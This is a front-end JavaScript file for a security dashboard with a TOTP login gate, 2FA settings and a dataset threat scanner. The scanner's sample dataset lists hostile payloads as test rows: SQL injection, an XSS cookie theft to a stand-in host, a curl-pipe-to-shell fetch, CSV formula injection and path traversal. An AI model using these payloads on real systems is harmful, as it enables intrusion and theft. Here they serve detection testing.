(() => {
  const style = document.createElement('style');
  style.textContent = `
    #sentinel-navbar {
      position: fixed; top: 0; left: 0; right: 0; height: 56px; z-index: 9980;
      display: none; align-items: center; justify-content: space-between; gap: 12px;
      padding: 0 18px;
      background: rgba(2, 6, 23, 0.9);
      backdrop-filter: blur(12px);
      border-bottom: 1px solid #1e293b;
      font-family: ui-sans-serif, system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
      color: #e2e8f0;
    }
    #sentinel-desktop-dock {
      position: fixed; right: 16px; bottom: 16px; z-index: 9980;
      display: flex; align-items: center; gap: 8px;
    }
    .snav-brand {
      display: flex; align-items: center; gap: 10px; flex-shrink: 0; text-decoration: none; color: inherit;
    }
    .snav-logo {
      width: 30px; height: 30px; border-radius: 8px; display: grid; place-items: center;
      background: linear-gradient(135deg, rgba(34,211,238,0.22), rgba(168,85,247,0.25));
      border: 1px solid rgba(34,211,238,0.45); color: #22d3ee; font-weight: 800; font-size: 14px;
    }
    .snav-title { font-weight: 700; font-size: 14px; letter-spacing: 0.03em; }
    .snav-badge {
      font-family: monospace; font-size: 10px; padding: 2px 6px; border-radius: 6px;
      background: rgba(34,211,238,0.14); color: #22d3ee; border: 1px solid rgba(34,211,238,0.3);
    }
    .snav-links {
      display: flex; align-items: center; gap: 4px; overflow-x: auto; scrollbar-width: none;
    }
    .snav-links::-webkit-scrollbar { display: none; }
    .snav-link {
      background: transparent; border: 1px solid transparent; color: #94a3b8;
      padding: 6px 10px; border-radius: 8px; font-size: 12px; font-weight: 600;
      cursor: pointer; white-space: nowrap; transition: all 0.15s;
    }
    .snav-link:hover { color: #f8fafc; background: rgba(30,41,59,0.7); border-color: #334155; }
    .snav-link.active { color: #22d3ee; background: rgba(34,211,238,0.12); border-color: rgba(34,211,238,0.35); }
    .snav-right { display: flex; align-items: center; gap: 8px; flex-shrink: 0; }
    .snav-auth-btn {
      display: inline-flex; align-items: center; gap: 6px;
      padding: 6px 12px; border-radius: 999px;
      background: rgba(15, 23, 42, 0.95); color: #e2e8f0;
      border: 1px solid rgba(56, 189, 248, 0.45);
      font-size: 12px; font-weight: 600; cursor: pointer; white-space: nowrap;
    }
    .snav-auth-btn:hover { border-color: #38bdf8; background: #1e293b; }
    .snav-menu-btn {
      display: none; background: #0f172a; border: 1px solid #334155; color: #e2e8f0;
      padding: 5px 9px; border-radius: 8px; font-size: 15px; cursor: pointer;
    }
    #sentinel-mobile-nav { display: none; }
    @media (max-width: 900px) {
      .snav-links {
        display: none; position: fixed; top: 56px; left: 0; right: 0;
        flex-direction: column; align-items: stretch; gap: 4px;
        background: rgba(2, 6, 23, 0.98); border-bottom: 1px solid #1e293b; padding: 10px 14px;
        z-index: 9981;
      }
      .snav-links.open { display: flex; }
      .snav-menu-btn { display: inline-flex; }
    }
    @media (max-width: 768px) {
      body { padding-top: 56px; padding-bottom: 68px; }
      #sentinel-desktop-dock { display: none; }
      #root aside { display: none !important; }
      #sentinel-navbar { display: flex; padding: 0 10px; gap: 6px; }
      .snav-badge { display: none; }
      .snav-title { font-size: 13px; }
      .snav-auth-btn { padding: 5px 9px; font-size: 11px; }
      #sentinel-mobile-nav {
        display: flex; align-items: center; gap: 4px; overflow-x: auto;
        scrollbar-width: none; -webkit-overflow-scrolling: touch;
        position: fixed; bottom: 0; left: 0; right: 0; height: 62px; z-index: 9980;
        background: rgba(2, 6, 23, 0.96); backdrop-filter: blur(12px);
        border-top: 1px solid #1e293b; padding: 4px 8px env(safe-area-inset-bottom, 4px);
        font-family: ui-sans-serif, system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
      }
      #sentinel-mobile-nav::-webkit-scrollbar { display: none; }
      .smob-item {
        display: flex; flex-direction: column; align-items: center; justify-content: center;
        flex: 0 0 auto; min-width: 76px;
        gap: 2px; background: transparent; border: 1px solid transparent; color: #94a3b8;
        font-size: 10px; font-weight: 600; cursor: pointer; border-radius: 8px; padding: 5px 8px;
        white-space: nowrap;
      }
      .smob-item span:first-child { font-size: 15px; line-height: 1; }
      .smob-item.active, .smob-item:active {
        color: #22d3ee; background: rgba(34,211,238,0.12); border-color: rgba(34,211,238,0.3);
      }
    }
    #ga-gate {
      position: fixed; inset: 0; z-index: 9999;
      background: radial-gradient(circle at 20% 10%, rgba(34,211,238,0.10), transparent 45%),
                  radial-gradient(circle at 80% 90%, rgba(168,85,247,0.12), transparent 45%),
                  rgba(2, 6, 23, 0.96);
      backdrop-filter: blur(10px);
      display: grid; place-items: center; padding: 20px;
      font-family: ui-sans-serif, system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
      color: #e2e8f0;
    }
    .ga-card {
      width: 100%; max-width: 420px;
      background: #0f172a; border: 1px solid #1e293b;
      border-radius: 16px; padding: 24px;
      box-shadow: 0 24px 60px rgba(0,0,0,0.6);
    }
    .ga-modal-backdrop {
      position: fixed; inset: 0; z-index: 9998;
      background: rgba(2, 6, 23, 0.8); backdrop-filter: blur(6px);
      display: grid; place-items: center; padding: 20px;
      font-family: ui-sans-serif, system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
      color: #e2e8f0;
    }
    .ga-modal {
      width: 100%; max-width: 560px;
      background: #0f172a; border: 1px solid #334155;
      border-radius: 16px; padding: 24px;
      box-shadow: 0 24px 60px rgba(0,0,0,0.65);
    }
    .ga-pill-btn {
      position: fixed; right: 16px; bottom: 16px; z-index: 9990;
      display: inline-flex; align-items: center; gap: 8px;
      padding: 9px 14px; border-radius: 999px;
      background: rgba(15, 23, 42, 0.92); color: #e2e8f0;
      border: 1px solid rgba(56, 189, 248, 0.45);
      font-size: 12px; font-weight: 600; cursor: pointer;
      box-shadow: 0 10px 25px rgba(0,0,0,0.45);
      backdrop-filter: blur(8px);
    }
    .ga-pill-btn:hover { border-color: #38bdf8; background: #1e293b; }
    .ga-input {
      width: 100%; box-sizing: border-box;
      padding: 10px 12px; border-radius: 10px;
      background: #020617; border: 1px solid #334155;
      color: #f8fafc; font-size: 13px; outline: none;
    }
    .ga-input:focus { border-color: #22d3ee; }
    .ga-btn {
      padding: 10px 14px; border-radius: 10px; border: 1px solid #334155;
      background: #1e293b; color: #f8fafc; font-size: 13px; font-weight: 600;
      cursor: pointer;
    }
    .ga-btn:hover:not(:disabled) { background: #334155; }
    .ga-btn:disabled { opacity: 0.45; cursor: not-allowed; }
    .ga-btn-primary {
      background: linear-gradient(135deg, #06b6d4, #6366f1); border-color: transparent;
    }
    .ga-btn-primary:hover:not(:disabled) { filter: brightness(1.08); background: linear-gradient(135deg, #06b6d4, #6366f1); }
    .ga-btn-danger { border-color: rgba(248,113,113,0.45); color: #fca5a5; background: rgba(127,29,29,0.25); }
    .ga-qr-wrap {
      width: 176px; height: 176px; padding: 10px;
      background: #fff; border-radius: 12px; flex-shrink: 0;
    }
    .ga-qr-wrap svg { width: 100%; height: 100%; display: block; }
    .ga-err { color: #f87171; font-size: 12px; margin-top: 8px; }
    .ga-ok { color: #34d399; font-size: 12px; margin-top: 8px; }
  `;
  document.head.appendChild(style);

  let currentUser = null;
  let pendingChallengeId = null;

  async function api(url, opts = {}) {
    const res = await fetch(url, {
      credentials: 'same-origin',
      headers: { 'Content-Type': 'application/json', ...(opts.headers || {}) },
      ...opts,
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok) throw new Error(data.error || `Request failed (${res.status})`);
    return data;
  }

  function esc(str) {
    return String(str ?? '').replace(/[&<>"']/g, (c) => ({
      '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
    }[c]));
  }

  function removeGate() {
    const gate = document.getElementById('ga-gate');
    if (gate) gate.remove();
    ensureFloatingButton();
  }

  function renderGate() {
    let gate = document.getElementById('ga-gate');
    if (!gate) {
      gate = document.createElement('div');
      gate.id = 'ga-gate';
      document.body.appendChild(gate);
    }

    gate.innerHTML = `
      <div class="ga-card">
        <div style="display:flex;align-items:center;gap:12px;margin-bottom:18px">
          <div style="width:40px;height:40px;border-radius:10px;display:grid;place-items:center;background:linear-gradient(135deg,rgba(34,211,238,0.2),rgba(168,85,247,0.25));border:1px solid rgba(34,211,238,0.45);color:#22d3ee;font-weight:800;font-size:18px">S</div>
          <div style="flex:1">
            <div style="font-weight:700;font-size:16px">CSTD Sentinel AI</div>
            <div style="font-size:12px;color:#94a3b8">Backend Auth &amp; Google Authenticator TOTP</div>
          </div>
          <button id="ga-gate-close" type="button" class="ga-btn" style="padding:6px 10px">✕</button>
        </div>

        <form id="ga-login-form" style="display:grid;gap:12px">
          <div>
            <label style="display:block;font-size:12px;color:#94a3b8;margin-bottom:4px">Operator ID</label>
            <input id="ga-user" class="ga-input" type="text" placeholder="Sentinel_Admin" autocomplete="username" required />
          </div>
          <div>
            <label style="display:block;font-size:12px;color:#94a3b8;margin-bottom:4px">Passkey</label>
            <input id="ga-pass" class="ga-input" type="password" placeholder="Enter operator passkey" autocomplete="current-password" required />
          </div>
          <div id="ga-login-err" class="ga-err" style="display:none"></div>
          <button type="submit" class="ga-btn ga-btn-primary">Sign In to Command Center</button>
          <button id="ga-demo-btn" type="button" class="ga-btn">Instant Demo Access (Read-Only)</button>
        </form>

        <form id="ga-2fa-form" style="display:none;gap:12px">
          <div style="display:inline-block;align-self:start;padding:4px 10px;border-radius:999px;background:rgba(168,85,247,0.18);border:1px solid rgba(168,85,247,0.45);color:#d8b4fe;font-size:11px;font-weight:700">GOOGLE AUTHENTICATOR REQUIRED</div>
          <p style="margin:0;font-size:12.5px;color:#94a3b8">
            Open <strong>Google Authenticator</strong> and enter the 6-digit TOTP code for <strong>CSTD Sentinel AI</strong>.
          </p>
          <div>
            <label style="display:block;font-size:12px;color:#94a3b8;margin-bottom:4px">6-Digit TOTP Code</label>
            <input id="ga-totp-code" class="ga-input" type="text" inputmode="numeric" maxlength="6" pattern="\\d{6}" placeholder="000000" autocomplete="one-time-code" style="font-family:monospace;font-size:18px;letter-spacing:0.25em;text-align:center" required />
          </div>
          <div id="ga-2fa-err" class="ga-err" style="display:none"></div>
          <button type="submit" class="ga-btn ga-btn-primary">Verify &amp; Enter Command Center</button>
          <button id="ga-back-btn" type="button" class="ga-btn">Back to Sign In</button>
        </form>
      </div>
    `;

    const loginForm = document.getElementById('ga-login-form');
    const twofaForm = document.getElementById('ga-2fa-form');
    const loginErr = document.getElementById('ga-login-err');
    const twofaErr = document.getElementById('ga-2fa-err');
    document.getElementById('ga-gate-close').onclick = () => removeGate();

    loginForm.addEventListener('submit', async (e) => {
      e.preventDefault();
      loginErr.style.display = 'none';
      try {
        const res = await api('/api/auth/login', {
          method: 'POST',
          body: JSON.stringify({
            username: document.getElementById('ga-user').value.trim(),
            password: document.getElementById('ga-pass').value,
          }),
        });
        if (res.requires2FA) {
          pendingChallengeId = res.challengeId;
          loginForm.style.display = 'none';
          twofaForm.style.display = 'grid';
          document.getElementById('ga-totp-code').focus();
          return;
        }
        currentUser = res.user;
        removeGate();
      } catch (err) {
        loginErr.textContent = err.message;
        loginErr.style.display = 'block';
      }
    });

    twofaForm.addEventListener('submit', async (e) => {
      e.preventDefault();
      twofaErr.style.display = 'none';
      try {
        const res = await api('/api/auth/verify-2fa', {
          method: 'POST',
          body: JSON.stringify({
            challengeId: pendingChallengeId,
            code: document.getElementById('ga-totp-code').value.trim(),
          }),
        });
        pendingChallengeId = null;
        currentUser = res.user;
        removeGate();
      } catch (err) {
        twofaErr.textContent = err.message;
        twofaErr.style.display = 'block';
      }
    });

    document.getElementById('ga-back-btn').addEventListener('click', () => {
      pendingChallengeId = null;
      twofaForm.style.display = 'none';
      loginForm.style.display = 'grid';
      twofaErr.style.display = 'none';
    });

    document.getElementById('ga-demo-btn').addEventListener('click', async () => {
      loginErr.style.display = 'none';
      try {
        const res = await api('/api/auth/login', {
          method: 'POST',
          body: JSON.stringify({ demo: true }),
        });
        currentUser = res.user;
        removeGate();
      } catch (err) {
        loginErr.textContent = err.message;
        loginErr.style.display = 'block';
      }
    });
  }

  const NAV_ITEMS = [
    { icon: '🛡️', short: 'SOC Center', label: 'SOC Command Center', match: 'SOC Command Center' },
    { icon: '🤖', short: 'AI Threat', label: 'AI Threat Detection', match: 'AI Threat Detection' },
    { icon: '🧱', short: 'DB Firewall', label: 'Database Firewall', match: 'Database Firewall' },
    { icon: '📊', short: 'Dataset EDA', label: 'Dataset Upload & Analysis', match: 'Dataset Upload & Analysis' },
    { icon: '🧠', short: 'Data Mining', label: 'Data Mining Studio', match: 'Data Mining Studio' },
    { icon: '🔒', short: 'File Vault', label: 'Secure File Vault', match: 'Secure File Vault' },
    { icon: '🧪', short: 'Sandbox', label: 'Threat Payload Sandbox', match: 'Threat Payload Sandbox' },
    { icon: '👤', short: 'User Auth', label: 'User Safety & Auth Center', match: 'User Safety & Auth Center' },
    { icon: '🔎', short: 'Forensics', label: 'Incident Forensics & IP Ban', match: 'Incident Forensics & IP Ban' },
  ];

  function ensureNavbar() {
    let nav = document.getElementById('sentinel-navbar');
    if (!nav) {
      nav = document.createElement('nav');
      nav.id = 'sentinel-navbar';
      nav.setAttribute('aria-label', 'Primary Navigation');
      document.body.prepend(nav);
    }

    const linksHtml = NAV_ITEMS.map(
      (item) => `<button type="button" class="snav-link" data-nav-match="${esc(item.match)}">${esc(item.label)}</button>`
    ).join('');

    const authLabel = currentUser
      ? `🔐 ${esc(currentUser.name)} (${currentUser.twoFactor ? '2FA On' : '2FA Off'})`
      : '🔐 Google Auth TOTP';

    nav.innerHTML = `
      <div class="snav-brand">
        <button id="snav-menu-toggle" type="button" class="snav-menu-btn" aria-label="Toggle navigation">☰</button>
        <div class="snav-logo">S</div>
        <span class="snav-title">CSTD Sentinel AI</span>
        <span class="snav-badge">SOC</span>
      </div>
      <div id="snav-links" class="snav-links">${linksHtml}</div>
      <div class="snav-right">
        <button id="snav-sanitizer-btn" type="button" class="snav-auth-btn" style="border-color:rgba(52,211,153,0.45);color:#6ee7b7">🧹 Dataset Sanitizer</button>
        <button id="ga-floating-btn" type="button" class="snav-auth-btn">${authLabel}</button>
      </div>
    `;

    const linksWrap = document.getElementById('snav-links');
    document.getElementById('snav-menu-toggle').onclick = () => {
      linksWrap.classList.toggle('open');
    };

    nav.querySelectorAll('.snav-link').forEach((btn) => {
      btn.onclick = () => {
        const match = btn.getAttribute('data-nav-match');
        const sidebarButtons = Array.from(document.querySelectorAll('#root button'));
        const target = sidebarButtons.find((b) => (b.textContent || '').includes(match));
        if (target) {
          target.click();
          nav.querySelectorAll('.snav-link').forEach((x) => x.classList.remove('active'));
          btn.classList.add('active');
        } else {
          renderGate();
        }
        linksWrap.classList.remove('open');
      };
    });

    document.getElementById('snav-sanitizer-btn').onclick = () => openSanitizerModal();
    document.getElementById('ga-floating-btn').onclick = () => {
      if (currentUser) openSettingsModal();
      else renderGate();
    };

    let mobNav = document.getElementById('sentinel-mobile-nav');
    if (!mobNav) {
      mobNav = document.createElement('nav');
      mobNav.id = 'sentinel-mobile-nav';
      mobNav.setAttribute('aria-label', 'Mobile App Navigation');
      document.body.appendChild(mobNav);
    }
    mobNav.innerHTML = NAV_ITEMS.map(
      (item, idx) => `<button type="button" class="smob-item${idx === 0 ? ' active' : ''}" data-mob-match="${esc(item.match)}"><span>${item.icon}</span><span>${esc(item.short)}</span></button>`
    ).join('');
    mobNav.querySelectorAll('[data-mob-match]').forEach((btn) => {
      btn.onclick = () => {
        const match = btn.getAttribute('data-mob-match');
        const target = Array.from(document.querySelectorAll('#root button')).find((b) => (b.textContent || '').includes(match));
        if (target) {
          target.click();
          mobNav.querySelectorAll('.smob-item').forEach((x) => x.classList.remove('active'));
          btn.classList.add('active');
          nav.querySelectorAll('.snav-link').forEach((x) => {
            x.classList.toggle('active', x.getAttribute('data-nav-match') === match);
          });
        } else {
          renderGate();
        }
      };
    });

    let dock = document.getElementById('sentinel-desktop-dock');
    if (!dock) {
      dock = document.createElement('div');
      dock.id = 'sentinel-desktop-dock';
      document.body.appendChild(dock);
    }
    dock.innerHTML = `
      <button id="sdock-sanitizer" type="button" class="snav-auth-btn" style="border-color:rgba(52,211,153,0.45);color:#6ee7b7">🧹 Dataset Sanitizer</button>
      <button id="sdock-auth" type="button" class="snav-auth-btn">${authLabel}</button>
    `;
    document.getElementById('sdock-sanitizer').onclick = () => openSanitizerModal();
    document.getElementById('sdock-auth').onclick = () => {
      if (currentUser) openSettingsModal();
      else renderGate();
    };
  }

  function openSanitizerModal() {
    let backdrop = document.getElementById('ga-modal-backdrop');
    if (backdrop) backdrop.remove();
    backdrop = document.createElement('div');
    backdrop.id = 'ga-modal-backdrop';
    backdrop.className = 'ga-modal-backdrop';
    document.body.appendChild(backdrop);

    let fileName = 'uploaded_dataset.csv';
    let rawContent = '';
    let report = null;
    let errMsg = '';
    let scanning = false;

    const SAMPLE_DIRTY = [
      'id,username,ip_address,query_or_payload,notes',
      '1,alice,10.0.4.12,"GET /api/health HTTP/1.1",Normal telemetry',
      '2,attacker1,185.220.101.44,"\' OR 1=1; DROP TABLE users; --",Suspicious login',
      '3,xss_bot,91.132.147.20,"<script>fetch(\'https://evil.tld?c=\'+document.cookie)</script>",Profile bio',
      '4,rce_probe,45.155.205.91,"; curl http://c2.bad/payload.sh | sh",Header dump',
      '5,excel_macro,172.16.0.9,"=CMD|\'/C calc\'!A0",Exported sheet formula',
      '6,lfi_scan,193.32.162.10,"../../../etc/passwd",Path probe'
    ].join('\n');

    const renderSanitizer = () => {
      const findingsHtml = report && report.findings.length > 0
        ? `<div style="max-height:210px;overflow:auto;border:1px solid #1e293b;border-radius:10px;margin-top:10px">
            <table style="width:100%;border-collapse:collapse;font-size:11.5px;text-align:left">
              <thead style="background:#020617;color:#94a3b8;position:sticky;top:0">
                <tr><th style="padding:7px">Row</th><th style="padding:7px">Col</th><th style="padding:7px">Threat</th><th style="padding:7px">Original</th><th style="padding:7px">Sanitized</th></tr>
              </thead>
              <tbody>
                ${report.findings.map((f) => `
                  <tr style="border-top:1px solid #1e293b">
                    <td style="padding:6px 7px">${f.row}</td>
                    <td style="padding:6px 7px">${esc(f.column)}</td>
                    <td style="padding:6px 7px;color:#fca5a5;font-weight:700">${esc(f.threats.join(', '))}</td>
                    <td style="padding:6px 7px;font-family:monospace;color:#f87171">${esc(f.original)}</td>
                    <td style="padding:6px 7px;font-family:monospace;color:#34d399">${esc(f.sanitized)}</td>
                  </tr>`).join('')}
              </tbody>
            </table>
          </div>`
        : report
          ? `<div class="ga-ok" style="margin-top:10px">No threats detected — dataset is 100% clean.</div>`
          : '';

      const reportHtml = report ? `
        <div style="margin-top:14px;padding:12px;border-radius:12px;background:#020617;border:1px solid #1e293b">
          <div style="display:grid;grid-template-columns:repeat(4,1fr);gap:8px;text-align:center">
            <div><div style="font-size:11px;color:#94a3b8">Rows Scanned</div><div style="font-size:16px;font-weight:700">${report.totalRows}</div></div>
            <div><div style="font-size:11px;color:#94a3b8">Threats Found</div><div style="font-size:16px;font-weight:700;color:${report.threatsFound ? '#f87171' : '#34d399'}">${report.threatsFound}</div></div>
            <div><div style="font-size:11px;color:#94a3b8">Cells Sanitized</div><div style="font-size:16px;font-weight:700;color:#fbbf24">${report.sanitizedCells}</div></div>
            <div><div style="font-size:11px;color:#94a3b8">Cleanliness</div><div style="font-size:16px;font-weight:700;color:#34d399">${report.cleanlinessScore}%</div></div>
          </div>
          ${findingsHtml}
          <div style="display:flex;justify-content:flex-end;margin-top:12px">
            <button id="san-download-btn" type="button" class="ga-btn ga-btn-primary">⬇ Download Clean Sanitized CSV</button>
          </div>
        </div>
      ` : '';

      backdrop.innerHTML = `
        <div class="ga-modal" style="max-width:760px;max-height:90vh;overflow:auto">
          <div style="display:flex;justify-content:space-between;align-items:center">
            <div>
              <div style="font-weight:700;font-size:16px">🧹 Real Dataset Threat Scanner &amp; Clean Sanitizer</div>
              <div style="font-size:12px;color:#94a3b8">Scans CSV/JSON datasets on the backend for SQLi, XSS, RCE, Path Traversal &amp; CSV Formula Injection, then outputs a clean file.</div>
            </div>
            <button id="san-close" type="button" class="ga-btn" style="padding:6px 10px">✕</button>
          </div>

          <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin-top:14px">
            <input id="san-file" type="file" accept=".csv,.tsv,.json,.txt" style="font-size:12px;color:#cbd5e1" />
            <button id="san-sample-btn" type="button" class="ga-btn" style="margin-left:auto">Load Sample Dirty Dataset</button>
          </div>

          <textarea id="san-textarea" class="ga-input" rows="5" placeholder="Or paste real CSV / JSON dataset rows here..." style="margin-top:10px;font-family:monospace;font-size:12px">${esc(rawContent)}</textarea>

          <div style="display:flex;gap:8px;align-items:center;margin-top:10px">
            <button id="san-run-btn" type="button" class="ga-btn ga-btn-primary" ${scanning ? 'disabled' : ''}>${scanning ? 'Scanning...' : '🔍 Scan & Sanitize Dataset'}</button>
            ${errMsg ? `<span class="ga-err" style="margin:0">${esc(errMsg)}</span>` : ''}
          </div>
          ${reportHtml}
        </div>
      `;

      document.getElementById('san-close').onclick = () => backdrop.remove();
      backdrop.onclick = (e) => { if (e.target === backdrop) backdrop.remove(); };

      document.getElementById('san-file').onchange = async (e) => {
        const f = e.target.files && e.target.files[0];
        if (!f) return;
        fileName = f.name;
        rawContent = await f.text();
        report = null;
        errMsg = '';
        renderSanitizer();
      };

      document.getElementById('san-sample-btn').onclick = () => {
        fileName = 'sample_threat_dataset.csv';
        rawContent = SAMPLE_DIRTY;
        report = null;
        errMsg = '';
        renderSanitizer();
      };

      document.getElementById('san-textarea').oninput = (e) => {
        rawContent = e.target.value;
      };

      document.getElementById('san-run-btn').onclick = async () => {
        errMsg = '';
        if (!rawContent.trim()) {
          errMsg = 'Upload a dataset file or paste CSV/JSON data first.';
          renderSanitizer();
          return;
        }
        scanning = true;
        renderSanitizer();
        try {
          report = await api('/api/dataset/scan', {
            method: 'POST',
            body: JSON.stringify({ filename: fileName, content: rawContent }),
          });
        } catch (err) {
          errMsg = err.message;
        } finally {
          scanning = false;
          renderSanitizer();
        }
      };

      const dlBtn = document.getElementById('san-download-btn');
      if (dlBtn && report) {
        dlBtn.onclick = () => {
          const blob = new Blob([report.sanitizedCsv], { type: 'text/csv;charset=utf-8' });
          const url = URL.createObjectURL(blob);
          const a = document.createElement('a');
          a.href = url;
          a.download = `sanitized_${fileName.replace(/\.[^.]+$/, '')}.csv`;
          a.click();
          URL.revokeObjectURL(url);
        };
      }
    };

    renderSanitizer();
  }

  function ensureFloatingButton() {
    ensureNavbar();
  }

  function updateFloatingButton() {
    const label = currentUser
      ? `🔐 ${currentUser.name} (${currentUser.twoFactor ? '2FA On' : '2FA Off'})`
      : '🔐 Google Auth TOTP';
    const btn = document.getElementById('ga-floating-btn');
    if (btn) btn.textContent = label;
    const dockBtn = document.getElementById('sdock-auth');
    if (dockBtn) dockBtn.textContent = label;
  }

  function openSettingsModal() {
    let backdrop = document.getElementById('ga-modal-backdrop');
    if (backdrop) backdrop.remove();
    backdrop = document.createElement('div');
    backdrop.id = 'ga-modal-backdrop';
    backdrop.className = 'ga-modal-backdrop';
    document.body.appendChild(backdrop);

    let setupData = null;
    let disableMode = false;
    let msg = { type: '', text: '' };

    const renderModal = () => {
      const readOnly = Boolean(currentUser?.permissions?.readOnly);
      let bodyHtml = '';

      if (setupData) {
        bodyHtml = `
          <div style="display:flex;gap:18px;flex-wrap:wrap;align-items:flex-start;margin-top:12px">
            <div class="ga-qr-wrap">${setupData.qrSvg}</div>
            <div style="flex:1;min-width:220px;display:grid;gap:10px">
              <div style="font-size:13px;font-weight:600">1. Scan QR in Google Authenticator</div>
              <div style="font-size:11.5px;color:#94a3b8">Or enter this Base32 key manually:</div>
              <div style="display:flex;align-items:center;justify-content:space-between;gap:8px;padding:8px 10px;background:#020617;border:1px solid #334155;border-radius:8px;font-family:monospace;font-size:12px;word-break:break-all">
                <span>${esc(setupData.formattedSecret)}</span>
                <button id="ga-copy-secret" type="button" class="ga-btn" style="padding:4px 8px;font-size:11px">Copy</button>
              </div>
              <div style="font-size:13px;font-weight:600;margin-top:4px">2. Enter 6-Digit Code to Activate</div>
              <div style="display:flex;gap:8px;flex-wrap:wrap">
                <input id="ga-setup-code" class="ga-input" type="text" inputmode="numeric" maxlength="6" placeholder="000000" style="width:140px;font-family:monospace;font-size:16px;letter-spacing:0.2em;text-align:center" />
                <button id="ga-enable-confirm" type="button" class="ga-btn ga-btn-primary">Verify &amp; Activate</button>
                <button id="ga-setup-cancel" type="button" class="ga-btn">Cancel</button>
              </div>
            </div>
          </div>
        `;
      } else if (disableMode) {
        bodyHtml = `
          <div style="margin-top:12px;display:grid;gap:10px">
            <div style="font-size:12.5px;color:#94a3b8">Enter your current 6-digit Google Authenticator code to disable 2FA:</div>
            <div style="display:flex;gap:8px;flex-wrap:wrap">
              <input id="ga-disable-code" class="ga-input" type="text" inputmode="numeric" maxlength="6" placeholder="000000" style="width:140px;font-family:monospace;font-size:16px;letter-spacing:0.2em;text-align:center" />
              <button id="ga-disable-confirm" type="button" class="ga-btn ga-btn-danger">Confirm Disable</button>
              <button id="ga-disable-cancel" type="button" class="ga-btn">Cancel</button>
            </div>
          </div>
        `;
      } else {
        bodyHtml = `
          <div style="display:flex;gap:10px;flex-wrap:wrap;margin-top:14px">
            <button id="ga-start-setup" type="button" class="ga-btn ga-btn-primary" ${readOnly ? 'disabled title="Disabled in Demo mode"' : ''}>
              ${currentUser?.twoFactor ? 'Re-link / Rotate Authenticator Key' : 'Set Up Google Authenticator'}
            </button>
            ${currentUser?.twoFactor ? `<button id="ga-start-disable" type="button" class="ga-btn ga-btn-danger" ${readOnly ? 'disabled title="Disabled in Demo mode"' : ''}>Disable 2FA</button>` : ''}
            <button id="ga-logout-btn" type="button" class="ga-btn" style="margin-left:auto">Sign Out</button>
          </div>
        `;
      }

      backdrop.innerHTML = `
        <div class="ga-modal">
          <div style="display:flex;justify-content:space-between;align-items:center">
            <div>
              <div style="font-weight:700;font-size:16px">Google Authenticator &amp; Backend TOTP</div>
              <div style="font-size:12px;color:#94a3b8">Operator: <strong>${esc(currentUser?.name)}</strong> (${esc(currentUser?.role)}) &middot; 2FA: <strong style="color:${currentUser?.twoFactor ? '#34d399' : '#fbbf24'}">${currentUser?.twoFactor ? 'Enabled' : 'Disabled'}</strong></div>
            </div>
            <button id="ga-close-modal" type="button" class="ga-btn" style="padding:6px 10px">✕</button>
          </div>
          ${bodyHtml}
          ${msg.text ? `<div class="${msg.type === 'ok' ? 'ga-ok' : 'ga-err'}">${esc(msg.text)}</div>` : ''}
        </div>
      `;

      document.getElementById('ga-close-modal').onclick = () => backdrop.remove();
      backdrop.onclick = (e) => { if (e.target === backdrop) backdrop.remove(); };

      const startBtn = document.getElementById('ga-start-setup');
      if (startBtn) {
        startBtn.onclick = async () => {
          msg = { type: '', text: '' };
          try {
            setupData = await api('/api/auth/2fa/setup', { method: 'POST' });
            renderModal();
          } catch (err) {
            msg = { type: 'err', text: err.message };
            renderModal();
          }
        };
      }

      const copyBtn = document.getElementById('ga-copy-secret');
      if (copyBtn && setupData) {
        copyBtn.onclick = async () => {
          await navigator.clipboard.writeText(setupData.secret).catch(() => {});
          msg = { type: 'ok', text: 'Base32 secret copied to clipboard.' };
          renderModal();
        };
      }

      const enableBtn = document.getElementById('ga-enable-confirm');
      if (enableBtn) {
        enableBtn.onclick = async () => {
          const code = document.getElementById('ga-setup-code').value.trim();
          try {
            const res = await api('/api/auth/2fa/enable', {
              method: 'POST',
              body: JSON.stringify({ code }),
            });
            currentUser.twoFactor = res.twoFactor;
            setupData = null;
            msg = { type: 'ok', text: res.message || 'Google Authenticator 2FA enabled.' };
            updateFloatingButton();
            renderModal();
          } catch (err) {
            msg = { type: 'err', text: err.message };
            renderModal();
          }
        };
      }

      const cancelSetup = document.getElementById('ga-setup-cancel');
      if (cancelSetup) cancelSetup.onclick = () => { setupData = null; msg = { type: '', text: '' }; renderModal(); };

      const startDisable = document.getElementById('ga-start-disable');
      if (startDisable) startDisable.onclick = () => { disableMode = true; msg = { type: '', text: '' }; renderModal(); };

      const confirmDisable = document.getElementById('ga-disable-confirm');
      if (confirmDisable) {
        confirmDisable.onclick = async () => {
          const code = document.getElementById('ga-disable-code').value.trim();
          try {
            const res = await api('/api/auth/2fa/disable', {
              method: 'POST',
              body: JSON.stringify({ code }),
            });
            currentUser.twoFactor = res.twoFactor;
            disableMode = false;
            msg = { type: 'ok', text: res.message || '2FA disabled.' };
            updateFloatingButton();
            renderModal();
          } catch (err) {
            msg = { type: 'err', text: err.message };
            renderModal();
          }
        };
      }

      const cancelDisable = document.getElementById('ga-disable-cancel');
      if (cancelDisable) cancelDisable.onclick = () => { disableMode = false; msg = { type: '', text: '' }; renderModal(); };

      const logoutBtn = document.getElementById('ga-logout-btn');
      if (logoutBtn) {
        logoutBtn.onclick = async () => {
          await api('/api/auth/logout', { method: 'POST' }).catch(() => {});
          currentUser = null;
          backdrop.remove();
          renderGate();
        };
      }
    };

    renderModal();
  }

  window.addEventListener('sentinel-auth-changed', (e) => {
    if (e.detail) {
      currentUser = e.detail;
      ensureFloatingButton();
    }
  });

  (async () => {
    try {
      const res = await api('/api/auth/session');
      if (res.authenticated && res.user) {
        currentUser = res.user;
      }
    } catch {
      // Not signed in yet
    }
    ensureFloatingButton();
  })();
})();
